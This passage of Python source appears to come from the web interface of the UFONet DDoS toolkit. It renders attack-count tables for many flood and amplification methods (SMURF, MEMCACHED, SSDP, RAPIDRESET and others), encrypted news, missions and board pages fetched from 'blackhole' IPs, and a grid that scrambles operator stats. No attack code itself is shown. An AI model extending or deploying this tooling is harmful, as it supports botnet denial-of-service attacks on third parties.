<td>PINGER:</td><td align='right'><font color='cyan'>""" + str(self.apinger) + """</font></td>
<td>UFOUDP:</td><td align='right'><font color='cyan'>""" + str(self.aufoudp) + """</font></td>
<td>MEMCACHED:</td><td align='right'><font color='cyan'>""" + str(self.amemcached) + """</font></td></tr>
<tr>
<td>CHARGEN:</td><td align='right'><font color='cyan'>""" + str(self.achargen) + """</font></td>
<td>CLDAP:</td><td align='right'><font color='cyan'>""" + str(self.acldap) + """</font></td>
<td>SSDP:</td><td align='right'><font color='cyan'>""" + str(self.assdp) + """</font></td></tr>
<tr>
<td>QOTD:</td><td align='right'><font color='cyan'>""" + str(self.aqotd) + """</font></td>
<td>TFTP:</td><td align='right'><font color='cyan'>""" + str(self.atftp) + """</font></td>
<td>WSDISCO:</td><td align='right'><font color='cyan'>""" + str(self.awsdisco) + """</font></td></tr>
<tr>
<td>COAP:</td><td align='right'><font color='cyan'>""" + str(self.acoap) + """</font></td>
<td>MSSQL:</td><td align='right'><font color='cyan'>""" + str(self.amssql) + """</font></td>
<td>ARMS:</td><td align='right'><font color='cyan'>""" + str(self.aarms) + """</font></td></tr>
<tr>
<td>PLEX:</td><td align='right'><font color='cyan'>""" + str(self.aplex) + """</font></td>
<td>NETBIOS:</td><td align='right'><font color='cyan'>""" + str(self.anetbios) + """</font></td>
<td>RIPV1:</td><td align='right'><font color='cyan'>""" + str(self.aripv1) + """</font></td></tr>
<tr>
<td>MIDDLEBOX:</td><td align='right'><font color='cyan'>""" + str(self.amiddlebox) + """</font></td>
<td>RAPIDRESET:</td><td align='right'><font color='cyan'>""" + str(self.arapidreset) + """</font></td>
<td>SLOWREAD:</td><td align='right'><font color='cyan'>""" + str(self.aslowread) + """</font></td></tr>
<tr>
<td>GOLDENEYE:</td><td align='right'><font color='cyan'>""" + str(self.agoldeneye) + """</font></td>
<td>FINFLOOD:</td><td align='right'><font color='cyan'>""" + str(self.afinflood) + """</font></td>
<td>TOTAL:</td><td align='right'><font color='red'>""" + str(total_extra_attacks) +"""</font></td>
</tr>
</table>
</td></tr></table>
<br><hr>
<div id="cmdOut"></div>
""" + self.pages["/footer"]

    def hmac_sha1(self, key, msg):
        # thin wrapper over core.crypto.hmac_sha1 (extracted from core/main.py)
        return _crypto_hmac_sha1(key, msg)

    def derive_keys(self, key):
        # thin wrapper over core.crypto.derive_keys (extracted from core/main.py)
        return _crypto_derive_keys(key)

    def decrypt(self, key, text):
        # thin wrapper over core.crypto.decrypt: identical scheme, identical
        # quirks (see the behaviour table in core/crypto.py). The plaintext is
        # still exposed on self.decryptedtext for the GlobalNet decrypt path.
        _out = _crypto_decrypt(key, text)
        if isinstance(_out, str):
            if _out == '':
                return '' # malformed-length payload, nothing buffered (as before)
            self.decryptedtext = _out
        elif isinstance(_out, bytes):
            self.decryptedtext = _out # non-utf8 plaintext, as before
        return None

    def encrypt(self, key, text):
        try:
            key = base64.b64encode(str(key))
        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
            key = base64.b64encode(key.encode('utf-8'))
        c = Cipher(key, text)
        msg = c.encrypt()
        try:
            msg = msg.decode('utf-8')
        except (ValueError, IndexError, KeyError, AttributeError, TypeError):
            pass
        c.set_text(msg)
        self.encryptedtext = str(msg)

    def html_news(self):
        return self.pages["/header"] + """<script language="javascript">
function Decrypt(){
        news_key=document.getElementById("news_key").value
        if(news_key == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="news_key="+escape(news_key)
         runCommandX("cmd_decrypt",params)
         document.getElementById("nb1").style.display = "none";
         }
      }
</script>
<script language="javascript">
function RefreshNews(){
        news_source=document.getElementById("news_source").value
        if(news_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="news_source="+escape(news_source)
         runCommandX("cmd_refresh_news",params)
         document.getElementById("nb1").style.display = "none";
         setTimeout("location.reload()", 10000)
         }
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center><table cellpadding="2" cellspacing="2"><tr><td><table cellpadding="5" cellspacing="5"><tr>
<td>Blackhole/IP:</td>
<td><input type="text" name="news_source" id="news_source" size="20" value='"""+default_blackhole+"""'></td> 
</tr></table></td><td><button title="Search for news on that blackhole..." onclick="RefreshNews()" style="color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;">Search News...</button></td></tr></table>
<hr>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('Psihiz says: """ + self.ranking + """... Welcome to the Crypto-News!...');"><img src='data:image/png;base64,"""+self.alien1_img+"""'></a></td><td>
<table cellpading="5" cellspacing="10"><tr><td>
<form method='GET'>
Your key: <input type="text" name="news_key" id="news_key" size="20" value='"""+str(self.crypto_key)+"""'>
</td></tr><tr><td>
<a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt();>Try decryption!</a>
</form>
</td></tr></table></td></tr></table>
<hr><br>
</center>
Last update: <font color='"""+ self.news_status_color + """'>"""+ self.news_datetime + """</font><br><br>
<div id="cmdOut"></div>
<div id="nb1" style="display: block;">"""+self.news_text+"""</div><br><br>
""" + self.pages["/footer"]

    def html_tv(self):
        return self.pages["/header"] + """<script language="javascript">
function Decrypt_tv(){
        tv_deckey=document.getElementById("tv_deckey").value
        if(tv_deckey == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="tv_deckey="+escape(tv_deckey)
         runCommandX("cmd_decrypt_tv",params)
         document.getElementById("nb1").style.display = "none";
         }
      }
</script>
<script language="javascript">
function RefreshTv(){
        tv_source=document.getElementById("tv_source").value
        if(tv_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="tv_source="+escape(tv_source)
         runCommandX("cmd_refresh_tv",params)
         document.getElementById("nb1").style.display = "none";
         setTimeout("location.reload()", 10000)
         }
      }
</script>
<script type="text/javascript">
function PlayTV(url_tv){
    var player=document.getElementById('player');
    var tv_stream_source=document.getElementById('player');
    var tv_a=document.getElementById('tv_a');
    var tv_p=document.getElementById('tv_p');
    tv_stream_source.src=url_tv;
    tv_a.href=url_tv;
    tv_p.innerHTML=url_tv;
    player.load();
    player.play(); 
}
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center><table cellpadding="2" cellspacing="2"><tr><td><table cellpadding="5" cellspacing="5"><tr>
<td>Blackhole/IP:</td>
<td><input type="text" name="tv_source" id="tv_source" size="20" value='"""+default_blackhole+"""'></td> 
</tr></table></td><td><button title="Search for videos on that blackhole..." onclick="RefreshTv()" style="color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;">Search TV...</button></td></tr></table>
<hr>
<table cellpadding="5" cellspacing="5">
<tr>
  <td><a href="javascript:alert('GrouNmnrrürr says: """ + self.ranking + """... Welcome to the Crypto-TV!...');"><img src='data:image/png;base64,"""+self.alien5_img+"""'></a></td>
<td>
  <table cellpading="5" cellspacing="10"><tr><td>
   <form method='GET'>
     Your key: <input type="text" name="tv_deckey" id="tv_deckey" size="20" value='"""+str(self.crypto_key)+"""'>
    </td></tr><tr><td>
    <a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_tv();>Try decryption!</a>
  </form>
</td></tr></table>
</td></tr></table>
<br>
<hr><br>
Last update: <font color='"""+ self.tv_status_color + """'>"""+ self.tv_datetime + """</font><br><br>
<div id="cmdOut"></div>
<div id="nb1" style="display: block;">"""+self.tv_text+"""</div><br><br>
""" + self.pages["/footer"]

    def html_missions(self):
        return self.pages["/header"] + """<script language="javascript">
function Decrypt(){
        missions_key=document.getElementById("missions_key").value
        if(missions_key == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="missions_key="+escape(missions_key)
         runCommandX("cmd_decrypt",params)
         document.getElementById("nb1").style.display = "none";
         }
      }
</script>
<script language="javascript">
function RefreshMissions(){
        missions_source=document.getElementById("missions_source").value
        if(missions_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="missions_source="+escape(missions_source)
         runCommandX("cmd_refresh_missions",params)
         document.getElementById("nb1").style.display = "none";
         setTimeout("location.reload()", 10000)
         }
      }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center><table cellpadding="2" cellspacing="2"><tr><td><table cellpadding="5" cellspacing="5"><tr>
<td>Blackhole/IP:</td>
<td><input type="text" name="missions_source" id="missions_source" size="20" value='"""+default_blackhole+"""'></td> 
</tr></table></td><td><button title="Search for missions on that blackhole..." onclick="RefreshMissions()" style="color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;">Search missions...</button></td></tr></table>
<hr>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('Mnahät says: """ + self.ranking + """... Welcome to the Crypto-Missions!...');"><img src='data:image/png;base64,"""+self.alien2_img+"""'></a></td><td>
<table cellpading="5" cellspacing="10"><tr><td>
<form method='GET'>
Your key: <input type="text" name="missions_key" id="missions_key" size="20" value='"""+str(self.crypto_key)+"""'>
</td></tr><tr><td>
<a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt();>Try decryption!</a>
</form>
</td></tr></table></td></tr></table>
<hr><br>
</center>
Last update: <font color='"""+ self.missions_status_color + """'>"""+ self.missions_datetime + """</font><br><br>
<div id="cmdOut"></div>
<div id="nb1" style="display: block;">"""+self.missions_text+"""</div><br><br>
""" + self.pages["/footer"]

    def html_board(self):
        self.board_welcome = "<div id='board_warning' style='display: none;'><pre><u>Board guidelines:</u> <br><br> 1) Shared message board for operators. <br> 2) Be civil &mdash; no harassment. <br> 3) Don't post credentials, targets or anything you can't share. <br> 4) Content may be moderated or removed without notice. <br> 5) Help, feedback and donations &rarr; <a href='/help' target='_blank'>HERE</a></pre></div>" # relative link: works whatever host/port the GUI is bound to
        self.board_topic = "<select id='board_selector'><option value='general'>GENERAL</option><option value='opsec'> - OPSEC: #UFOSTORM</option><option value='faq'>UFONET/FAQ</option><option value='bugs'>UFONET/BUGS</option><option value='media'>UFONET/MEDIA</option></select>"
        self.board_send_msg = "<button title='Send your message to the Board (REMEMBER: you will cannot remove it!)...' onclick='SendMessage()'>SEND IT!</button>"
        if '"profile_token": "NONE"' in open(self.mothership_boardcfg_file).read():
            device_state = "OFF"
            device = "BOARD device: <font color='red'>OFF</font><br>"
        else:
            device_state = "ON"
            self.moderator_text = ''.join(random.sample(self.moderator_text,len(self.moderator_text)))
            boardcfg_json_file = open(self.mothership_boardcfg_file, "r") # extract mothership boardcfg
            data = json.load(boardcfg_json_file)
            boardcfg_json_file.close()
            profile_token = data["profile_token"]
            profile_icon = data["profile_icon"]
            profile_nick = data["profile_nick"]
            self.profile_nick.encode('utf-8')
            operator_img = open("core/images/crew/"+profile_icon+".txt").read()
            device = "<u>OPERATOR/LINK:</u> <font color='green'>ON</font><br><table cellpadding='5'><tr><td><img src='data:image/png;base64,"+operator_img+"'></td></tr><tr><td> -NICKNAME: "+str(self.profile_nick)+"</td></tr><tr><td> -ID: "+str(profile_token)+"</td></tr></table>"
        if device_state == "OFF":
            board_filter = ""
        else:
            board_filter = "<table cellpadding='5' border='1'><tr><td><input type='radio' name='filter' id='filter_all' value='ALL' CHECKED>/ALL<br> </td><td><input type='radio' name='filter' id='filter_general' value='GENERAL'>/GENERAL</td><td><input type='radio' name='filter' id='filter_opsec' value='OPSEC'>/#OPSEC<br> </td><td><input type='radio' name='filter' id='filter_faq' value='FAQ'>/FAQ</td><td><input type='radio' name='filter' id='filter_bugs' value='BUGS'>/BUGS</td><td><input type='radio' name='filter' id='filter_media' value='MEDIA'>/MEDIA</td></tr></table>"
        if device_state == "OFF":
            sync_panel = ""
        else:
            sync_panel = "<table cellpadding='2' cellspacing='2'><tr><td><table cellpadding='5' cellspacing='5'><tr><td>Blackhole/IP:</td><td><input type='text' name='board_source' id='board_source' size='20' value='"+default_blackhole+"'></td></tr></table></td><td><button title='Search for posts on that blackhole...' onclick='SyncBoard()' style='color:yellow; height:40px; width:200px; font-weight:bold; background-color:red; border: 2px solid yellow;'>Sync device...</button></td></tr></table><br><hr>"
        if device_state == "OFF":
            board_panel = ""
        else:
            with open(self.board_file) as f:
                for line in f:
                    line = line.strip()
                    self.board_warning += "\n" + " " + line + " " + "\n"
            f.close()
            self.moderator_text = re.sub("(.{100})", "\\1\n", self.moderator_text, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
            l = time.ctime(os.path.getmtime(self.board_file)) # get last modified time
            board_panel = "<form method='GET'><table cellpadding='5'><tr><td><table cellpadding='10' border='1'><tr><td><table cellpadding='10' border='1'><tr><td> <input type='radio' name='board_action' id='read' onclick='javascript:OptionsCheck();' CHECKED> READ<br> </td><td> <input type='radio' name='board_action' id='write' onclick='javascript:OptionsCheck();'> WRITE<br></td></tr></table></td><td> KEY: <input type='text' name='board_key' id='board_key' size='20' value='"+str(self.crypto_key)+"'> </td></tr></table></td><td><div style='display:block' id='board_read'><table cellpadding='5'><tr><td>"+board_filter+"</td></tr><tr><td><a style='color:red;text-decoration:underline red;' onclick=javascript:Decrypt_board();>Try decryption!</a></td></tr></table></div></td></tr><tr><td>"+self.board_welcome+"</td><td><div style='display:none' id='board_send'><table cellpadding='10' border='1'><tr><td><table cellpadding='10' border='1'><tr><td>Blackhole/IP:</td><td><input type='text' name='board_source_send' id='board_source_send' size='20' value='"+default_blackhole+"'></td></tr><tr><td>TOPIC:</td><td>"+self.board_topic+"</td></tr><tr><td>MESSAGE:</td><td><textarea rows='3' cols='50' name='stream_txt' id='stream_txt' maxlength='140' placeholder='Enter your message (1-140 chars)...'></textarea></td></tr><tr><td>"+self.board_send_msg+"</td></tr></table></td></tr></table></div></td></tr></table></form><br><hr><br><div id='sync_panel_block' name='sync_panel_block' style='display:none;'>"+sync_panel+"<br></div><u>CRYPTO-BOARD</u>: (Last Update: <font color='green'>"+str(l)+"</font>)<br><br><div id='cmdOut'></div><div id='nb1' style='display: block;'>"+self.moderator_text+"</div><br><br>"
        if device_state == "OFF":
            remove_profile = ""
        else:
            remove_profile = '| <button title="Syncronize data from a blackhole/board with your device..." onclick="Sync_panel()">DOWNLOAD!</button> | <button title="Remove your profile and turn OFF this device..." onclick="RemoveProfile()">TURN OFF!</button>'
        return self.pages["/header"] + """<script language="javascript"> 
function BoardProfile() {
        var win_board_profile = window.open("board_profile","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function RemoveProfile() {
        var win_board_profile = window.open("board_remove","_parent","fullscreen=no, titlebar=yes, top=180, left=320, width=720, height=460, resizable=yes", false);
      }
function Decrypt_board(){
        board_key=document.getElementById("board_key").value
        if (document.getElementById('filter_all').checked) {
          filter = document.getElementById('filter_all').value;
        }
        if (document.getElementById('filter_general').checked) {
          filter = document.getElementById('filter_general').value;
        }
        if (document.getElementById('filter_opsec').checked) {
          filter = document.getElementById('filter_opsec').value;
        }
        if (document.getElementById('filter_faq').checked) {
          filter = document.getElementById('filter_faq').value;
        }
        if (document.getElementById('filter_bugs').checked) {
          filter = document.getElementById('filter_bugs').value;
        }
        if (document.getElementById('filter_media').checked) {
          filter = document.getElementById('filter_media').value;
        }
        if(board_key == "") {
          window.alert("You need to enter a valid key (provided by someone)");
          return
         }else{
          params="board_key="+escape(board_key)+"&filter="+escape(filter)
         runCommandX("cmd_decrypt_moderator_board",params)
         document.getElementById("nb1").style.display = "none";
         }
       }
function OptionsCheck() {
    if (document.getElementById('read').checked) {
        document.getElementById('board_read').style.display = 'block';
        document.getElementById('board_send').style.display = 'none';
        document.getElementById('board_warning').style.display = 'none';
    } 
    else if(document.getElementById('write').checked) {
        document.getElementById('board_send').style.display = 'block';
        document.getElementById('board_warning').style.display = 'block';
        document.getElementById('board_read').style.display = 'none';
   }
}
function Sync_panel(){
         document.getElementById("sync_panel_block").style.display = "block";
       }
function SyncBoard(){
        document.getElementById('nb1').style.display = 'none';
        board_source=document.getElementById("board_source").value
        if(board_source == "") {
          window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
          return
         }else{
          params="board_source="+escape(board_source)
         runCommandX("cmd_sync_board",params)
         setTimeout("location.reload()", 10000)
         }
      }
</script>
<script language="javascript">
function SendMessage() {
        board_source=document.getElementById("board_source_send").value
        board_key=document.getElementById("board_key").value
        stream_txt=document.getElementById("stream_txt").value
        board_selector=document.getElementById("board_selector");
        board_topic = board_selector.options[board_selector.selectedIndex].value;
        if(board_key == "") {
            board_key='"""+str(self.crypto_key)+"""';
        }else{
          if(stream_txt == "") {
            window.alert("You need to enter a message! (~ 1-140 characters)");
            return
          }else{
           if(board_source == "") {
            window.alert("You need to enter a valid IP (with a 'blackhole' listening on).");
           return
          }else{
            params="board_source="+escape(board_source)+"&board_key="+escape(board_key)+"&board_topic="+escape(board_topic)+"&stream_txt="+escape(stream_txt)
            runCommandX("cmd_send_message_board",params)
            setTimeout("location.reload()", 10000)
           }
          }
        }
       }
</script>
</head><body bgcolor="black" text="yellow" style="font-family:Â Courier, 'Courier New', monospace;" onload="start()" onresize="resize()" onorientationchange="resize()" onmousedown="context.fillStyle='rgba(0,0,0,'+opacity+')'" onmouseup="context.fillStyle='rgb(0,0,0)'">
<canvas id="starfield" style="z-index:-1; background-color:#000000; position:fixed; top:0; left:0;"></canvas>
<br>
<center>
<table cellpadding="5" cellspacing="5"><tr>
<td><a href="javascript:alert('Riättth says: """ + self.ranking + """... Welcome to the Crypto-Board!. You can generate new identities every time that you want. But remember that, this can be a dangerous place. Just respect to others to be respected... Keep safe and enjoy it. COPYCAT!.');"><img src='data:image/png;base64,"""+self.board_img+"""'></a></td><td>
<table cellpading="5" cellspacing="10"><tr><td>"""+device+"""<br><button title="Set your profile for this device..." onclick="BoardProfile()">CONFIGURE!</button> """+remove_profile+"""
</td></tr></table></tr></table>
<hr><br>"""+board_panel+"""
""" + self.pages["/footer"]

    def generate_grid(self):
        with open(self.grid_file) as f:
            for line in f:
                line = line.strip()
            f.close()
            mothership_members = 0 # mothership_members stats bonus
            unknown_members = 0 # unknown (or non decrypted) mothership members
            grid_table = "<center><u>MEMBERS STATS:</u></center><br><table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><u>NICKNAME:</u></td><td align='center'><u>RANK:</u></td><td align='center'><u>CHARGO:</u></td><td align='center'><u>DORKING:</u></td><td align='center'><u>TRANSF:</u></td><td align='center'><u>MAX.CHARGO:</u></td><td align='center'><u>MISSIONS:</u></td><td align='center'><u>ATTACKS:</u></td><td align='center'><u>LOIC:</u></td><td align='center'><u>LORIS:</u></td><td align='center'><u>UFOSYN:</u></td><td align='center'><u>SPRAY:</u></td><td align='center'><u>SMURF:</u></td><td align='center'><u>XMAS:</u></td><td align='center'><u>NUKE:</u></td><td align='center'><u>TACHYON:</u></td><td align='center'><u>MONLIST:</u></td><td align='center'><u>FRAGGLE:</u></td><td align='center'><u>SNIPER:</u></td><td align='center'><u>UFOACK:</u></td><td align='center'><u>UFORST:</u></td><td align='center'><u>DROPER:</u></td><td align='center'><u>OVERLAP:</u></td><td align='center'><u>PINGER:</u></td><td align='center'><u>UFOUDP:</u></td><td align='center'><u>MEMCACHED:</u></td><td align='center'><u>CHARGEN:</u></td><td align='center'><u>CLDAP:</u></td><td align='center'><u>SSDP:</u></td><td align='center'><u>QOTD:</u></td><td align='center'><u>TFTP:</u></td><td align='center'><u>WSDISCO:</u></td><td align='center'><u>COAP:</u></td><td align='center'><u>MSSQL:</u></td><td align='center'><u>ARMS:</u></td><td align='center'><u>PLEX:</u></td><td align='center'><u>NETBIOS:</u></td><td align='center'><u>RIPV1:</u></td><td align='center'><u>MIDDLEBOX:</u></td><td align='center'><u>SLOWREAD:</u></td><td align='center'><u>GOLDENEYE:</u></td><td align='center'><u>RAPIDRESET:</u></td><td align='center'><u>FINFLOOD:</u></td><td align='center'><u>CONTACT:</u></td></tr>"
            for m in self.list_grid: # msg = nickname, ranking, chargo, dorking, transf, maxchargo, missions, attacks, loic, loris, ufosyn, spray, smurf, xmas, nuke, tachyon, monlist, fraggle, sniper, ufoack, uforst, droper, overlap, pinger, ufoudp, contact, ID
                if grid_msg_sep in m:
                    version = m.count(grid_msg_sep) # check UFONet stream version (made for compatibility with old motherships)
                    m = m.split(grid_msg_sep)
                    mothership_members = mothership_members + 1
                    grid_nickname = m[0][0:12]
                    grid_nickname = ''.join(random.sample(grid_nickname,len(grid_nickname))) # nickname (obfuscation+str12)
                    grid_ranking = m[1][0:4] # ranking (is parsed later using a symbol)
                    grid_ranking = ''.join(random.sample(grid_ranking,len(grid_ranking))) # ranking (obfuscation)
                    grid_totalchargo = m[2][0:4] # total chargo
                    grid_totalchargo = ''.join(random.sample(grid_totalchargo,len(grid_totalchargo))) # totalchargo (obfuscation)
                    grid_dorking = m[3][0:4] # dorking
                    grid_dorking = ''.join(random.sample(grid_dorking,len(grid_dorking))) # dorking (obfuscation)
                    grid_transferred = m[4][0:4] # transferred
                    grid_transferred = ''.join(random.sample(grid_transferred,len(grid_transferred))) # transferred (obfuscation)
                    grid_maxchargo = m[5][0:4] # maxchargo
                    grid_maxchargo = ''.join(random.sample(grid_maxchargo,len(grid_maxchargo))) # maxchargo (obfuscation)
                    grid_missions = m[6][0:4] # missions
                    grid_missions = ''.join(random.sample(grid_missions,len(grid_missions))) # missions (obfuscation)
                    grid_attacks = m[7][0:4] # attacks
                    grid_attacks = ''.join(random.sample(grid_attacks,len(grid_attacks))) # attacks (obfuscation)
                    grid_loic = m[8][0:4] # loic
                    grid_loic = ''.join(random.sample(grid_loic,len(grid_loic))) # loic (obfuscation)
                    _new_mod_names = ['memcached','chargen','cldap','ssdp','qotd','tftp','wsdisco','coap','mssql','arms','plex','netbios','ripv1','middlebox','slowread','goldeneye','rapidreset','finflood']
                    _np = "2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q=="[0:4]
                    _np = ''.join(random.sample(_np,len(_np)))
                    grid_memcached = grid_chargen = grid_cldap = grid_ssdp = grid_qotd = grid_tftp = grid_wsdisco = grid_coap = grid_mssql = grid_arms = grid_plex = grid_netbios = grid_ripv1 = grid_middlebox = grid_slowread = grid_goldeneye = grid_rapidreset = grid_finflood = _np
                    if version > 18: # v1.5
                        grid_loris = m[9][0:4] # loris
                        grid_loris = ''.join(random.sample(grid_loris,len(grid_loris))) # loris (obfuscation)
                        grid_ufosyn =  m[10][0:4] # ufosyn
                        grid_ufosyn = ''.join(random.sample(grid_ufosyn,len(grid_ufosyn))) # ufosyn (obfuscation)
                        grid_spray =  m[11][0:4] # spray
                        grid_spray = ''.join(random.sample(grid_spray,len(grid_spray))) # spray (obfuscation)
                        grid_smurf =  m[12][0:4] # smurf
                        grid_smurf = ''.join(random.sample(grid_smurf,len(grid_smurf))) # smurf (obfuscation)
                        grid_xmas =  m[13][0:4] # xmas
                        grid_xmas = ''.join(random.sample(grid_xmas,len(grid_xmas))) # xmas (obfuscation)
                        grid_nuke =  m[14][0:4] # nuke
                        grid_nuke = ''.join(random.sample(grid_nuke,len(grid_nuke))) # nuke (obfuscation)
                        grid_tachyon =  m[15][0:4] # tachyon
                        grid_tachyon = ''.join(random.sample(grid_tachyon,len(grid_tachyon))) # tachyon (obfuscation)
                        grid_monlist =  m[16][0:4] # monlist
                        grid_monlist = ''.join(random.sample(grid_monlist,len(grid_monlist))) # monlist (obfuscation)
                        grid_fraggle =  m[17][0:4] # fraggle
                        grid_fraggle = ''.join(random.sample(grid_fraggle,len(grid_fraggle))) # fraggle (obfuscation)
                        grid_sniper =  m[18][0:4] # sniper
                        grid_sniper = ''.join(random.sample(grid_sniper,len(grid_sniper))) # sniper (obfuscation)
                        grid_ufoack =  m[19][0:4] # ufoack
                        grid_ufoack = ''.join(random.sample(grid_ufoack,len(grid_ufoack))) # ufoack (obfuscation)
                        grid_uforst =  m[20][0:4] # uforst
                        grid_uforst = ''.join(random.sample(grid_uforst,len(grid_uforst))) # uforst (obfuscation)
                        grid_droper =  m[21][0:4] # droper
                        grid_droper = ''.join(random.sample(grid_droper,len(grid_droper))) # droper (obfuscation)
                        grid_overlap =  m[22][0:4] # overlap
                        grid_overlap = ''.join(random.sample(grid_overlap,len(grid_overlap))) # overlap (obfuscation)
                        grid_pinger =  m[23][0:4] # pinger
                        grid_pinger = ''.join(random.sample(grid_pinger,len(grid_pinger))) # pinger (obfuscation)
                        grid_ufoudp =  m[24][0:4] # ufoudp
                        grid_ufoudp = ''.join(random.sample(grid_ufoudp,len(grid_ufoudp))) # ufoudp (obfuscation)
                        if version > 26: # v2.0+: 18 extra mods at positions 25..42, contact at 43, id at 44
                            for _i, _name in enumerate(_new_mod_names):
                                try:
                                    _v = m[25 + _i][0:4]
                                    _v = ''.join(random.sample(_v,len(_v)))
                                except Exception:
                                    _v = _np
                                if _name == 'memcached':   grid_memcached = _v
                                elif _name == 'chargen':   grid_chargen = _v
                                elif _name == 'cldap':     grid_cldap = _v
                                elif _name == 'ssdp':      grid_ssdp = _v
                                elif _name == 'qotd':      grid_qotd = _v
                                elif _name == 'tftp':      grid_tftp = _v
                                elif _name == 'wsdisco':   grid_wsdisco = _v
                                elif _name == 'coap':      grid_coap = _v
                                elif _name == 'mssql':     grid_mssql = _v
                                elif _name == 'arms':      grid_arms = _v
                                elif _name == 'plex':      grid_plex = _v
                                elif _name == 'netbios':   grid_netbios = _v
                                elif _name == 'ripv1':     grid_ripv1 = _v
                                elif _name == 'middlebox': grid_middlebox = _v
                                elif _name == 'slowread':  grid_slowread = _v
                                elif _name == 'goldeneye': grid_goldeneye = _v
                                elif _name == 'rapidreset':grid_rapidreset = _v
                                elif _name == 'finflood':  grid_finflood = _v
                            try:
                                grid_contact = "<a href=javascript:alert('"+str(m[43][0:12])+"');>View</a>"
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_contact = "invalid"
                            try:
                                grid_id = m[44]
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = "invalid!"
                        else:
                            try:
                                grid_contact = "<a href=javascript:alert('"+str(m[25][0:12])+"');>View</a>" # js contact view (obfuscation)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_contact= "invalid"
                            try:
                                grid_id = m[26] # id (plain id)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_id = "invalid!"
                    if version == 18: # v1.4
                        grid_loris = m[9][0:4] # loris
                        grid_loris = ''.join(random.sample(grid_loris,len(grid_loris))) # loris (obfuscation)
                        grid_ufosyn =  m[10][0:4] # ufosyn
                        grid_ufosyn = ''.join(random.sample(grid_ufosyn,len(grid_ufosyn))) # ufosyn (obfuscation)
                        grid_spray =  m[11][0:4] # spray
                        grid_spray = ''.join(random.sample(grid_spray,len(grid_spray))) # spray (obfuscation)
                        grid_smurf =  m[12][0:4] # smurf
                        grid_smurf = ''.join(random.sample(grid_smurf,len(grid_smurf))) # smurf (obfuscation)
                        grid_xmas =  m[13][0:4] # xmas
                        grid_xmas = ''.join(random.sample(grid_xmas,len(grid_xmas))) # xmas (obfuscation)
                        grid_nuke =  m[14][0:4] # nuke
                        grid_nuke = ''.join(random.sample(grid_nuke,len(grid_nuke))) # nuke (obfuscation)
                        grid_tachyon =  m[15][0:4] # tachyon
                        grid_tachyon = ''.join(random.sample(grid_tachyon,len(grid_tachyon))) # tachyon (obfuscation)
                        grid_monlist =  m[16][0:4] # monlist
                        grid_monlist = ''.join(random.sample(grid_monlist,len(grid_monlist))) # monlist (obfuscation)
                        grid_fraggle = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==")[0:4] # not fraggle present
                        grid_fraggle = ''.join(random.sample(grid_fraggle,len(grid_fraggle))) # fraggle (obfuscation)
                        grid_sniper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==")[0:4] # not sniper present
                        grid_sniper = ''.join(random.sample(grid_sniper,len(grid_sniper))) # sniper (obfuscation)
                        grid_ufoack = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==")[0:4] # not ufoack present
                        grid_ufoack = ''.join(random.sample(grid_ufoack,len(grid_ufoack))) # ufoack (obfuscation)
                        grid_uforst = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==")[0:4] # not uforst present
                        grid_uforst = ''.join(random.sample(grid_uforst,len(grid_uforst))) # uforst (obfuscation)
                        grid_droper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==")[0:4] # not droper present
                        grid_droper = ''.join(random.sample(grid_droper,len(grid_droper))) # droper (obfuscation)
